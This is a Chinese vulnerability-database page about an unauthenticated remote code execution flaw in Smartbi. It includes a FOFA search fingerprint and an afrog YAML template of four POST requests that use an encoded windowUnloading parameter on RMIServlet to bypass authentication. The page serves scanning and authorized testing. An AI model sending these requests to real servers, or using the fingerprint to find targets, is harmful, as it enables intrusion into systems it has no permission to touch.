---
title: 'smartbi-windowunloading-other: Smartbi 远程代码执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: Smartbi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-windowunloading-other.yaml
biupoc_url: https://poc.biu.life/ti/eKHFxmRBCm2ctfmlEkH6nP1sKrONuR7IGKYhuqPEC72EF73D8IhO1VPjNleD6KEmOJkLDsMIo4cShEmFsSETLV-chqC_eyc6FHNiosp66vUownfFCA
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Smartbi%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/652865757
- https://da22le.github.io/smartbi-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C/
- https://blog.csdn.net/cups107/article/details/132455268
- https://www.secrss.com/articles/58121
- https://cn-sec.com/archives/1854622.html
- https://zhi.oscs1024.com/4976.html
- https://www.sxxdckj.com/cms/a/Smartbi-windowUnloading-shen-fen-ren-zheng-rao-guo-lou-dong.html
- https://zone.ci/aliyun/ali_nonvd/242737.html
- https://juejin.cn/post/7270394207897583675
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdok0
- https://qkl.seebug.org/vuldb/ssvid-99704
- https://ho1l0w-by.github.io/2023/09/21/Smartbi%E7%B3%BB%E5%88%97%E6%BC%8F%E6%B4%9E%E8%AF%A6%E8%A7%A3%EF%BC%9A/
- https://zhuanlan.zhihu.com/p/652318047
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://s4e.io/tools/smartbi-deserialization-of-untrusted-data
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/smartbi-windowunloading-other.yaml
---

# smartbi-windowunloading-other: Smartbi 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eKHFxmRBCm2ctfmlEkH6nP1sKrONuR7IGKYhuqPEC72EF73D8IhO1VPjNleD6KEmOJkLDsMIo4cShEmFsSETLV-chqC_eyc6FHNiosp66vUownfFCA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Smartbi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Smartbi可在未经过身份认证的情况下，调用后台接口，执行攻击者构造的代码，从而导致服务器失陷。FOFA: app="SMARTBI"

## PoC

```yaml
id: smartbi-windowunloading-other

info:
  name: Smartbi 远程代码执行漏洞
  author: xpoc
  severity: critical
  verified: true
  description: |
    Smartbi可在未经过身份认证的情况下，调用后台接口，执行攻击者构造的代码，从而导致服务器失陷。
    FOFA: app="SMARTBI"
  reference:
    - https://stack.chaitin.com/techblog/detail?id=122
  tags: smartbi,rce
  created: 2023/07/13

rules:
  r0:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet?windowUnloading=&%7a%44%70%34%57%70%34%67%52%69%70%2b%69%49%70%69%47%5a%70%34%44%52%77%36%2b%2f%4a%56%2f%75%75%75%37%75%4e%66%37%4e%66%4e%31%2f%75%37%31%27%2f%4e%4f%4a%4d%2f%4e%4f%4a%4e%2f%75%75%2f%4a%54
      body: |
        className=UserService&methodName=isLogged&params=[]
    expression: response.body.bcontains(b'H~CxOm')
  r1:
    request:
      method: POST
      path: /vision/RMIServlet?windowUnloading=&%7a%44%70%34%57%70%34%67%52%69%70%2b%69%49%70%69%47%5a%70%34%44%52%77%36%2b%2f%4a%56%2f%75%75%75%37%75%4e%66%37%4e%66%4e%31%2f%75%37%31%27%2f%4e%4f%4a%4d%2f%4e%4f%4a%4e%2f%75%75%2f%4a%54
      body: |
        className=UserService&methodName=isLogged&params=[]
    expression: response.body.bcontains(b'H~CxOm')
  r2:
    request:
      method: POST
      path: /smartbi/vision/RMIServlet?windowUnloading=%7a%44%70%34%57%70%34%67%52%69%70%2b%69%49%70%69%47%5a%70%34%44%52%77%36%2b%2f%4a%56%2f%75%75%75%37%75%4e%66%37%4e%66%4e%31%2f%75%37%31%27%2f%4e%4f%4a%4d%2f%4e%4f%4a%4e%2f%75%75%2f%4a%54
      body: |
        className=UserService&methodName=isLogged&params=[]
    expression: response.body.bcontains(b'H~CxOm')
  r3:
    request:
      method: POST
      path: /vision/RMIServlet?windowUnloading=%7a%44%70%34%57%70%34%67%52%69%70%2b%69%49%70%69%47%5a%70%34%44%52%77%36%2b%2f%4a%56%2f%75%75%75%37%75%4e%66%37%4e%66%4e%31%2f%75%37%31%27%2f%4e%4f%4a%4d%2f%4e%4f%4a%4e%2f%75%75%2f%4a%54
      body: |
        className=UserService&methodName=isLogged&params=[]
    expression: response.body.bcontains(b'H~CxOm')
expression: r0() || r1() || r2() || r3()
```

独立文件：[`pocs/2025/2025_smartbi-windowunloading-other-smartbi-远程代码执行漏洞.yaml`](../../pocs/2025/2025_smartbi-windowunloading-other-smartbi-远程代码执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-windowunloading-other.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Smartbi%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/652865757
- https://da22le.github.io/smartbi-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C/
- https://blog.csdn.net/cups107/article/details/132455268
- https://www.secrss.com/articles/58121
- https://cn-sec.com/archives/1854622.html
- https://zhi.oscs1024.com/4976.html
- https://www.sxxdckj.com/cms/a/Smartbi-windowUnloading-shen-fen-ren-zheng-rao-guo-lou-dong.html
- https://zone.ci/aliyun/ali_nonvd/242737.html
- https://juejin.cn/post/7270394207897583675
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdok0
- https://qkl.seebug.org/vuldb/ssvid-99704
- https://ho1l0w-by.github.io/2023/09/21/Smartbi%E7%B3%BB%E5%88%97%E6%BC%8F%E6%B4%9E%E8%AF%A6%E8%A7%A3%EF%BC%9A/
- https://zhuanlan.zhihu.com/p/652318047
- https://www.ch35tnut.com/zh-cn/vulnerability/smartbi-rce/
- https://s4e.io/tools/smartbi-deserialization-of-untrusted-data
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/smartbi-windowunloading-other.yaml
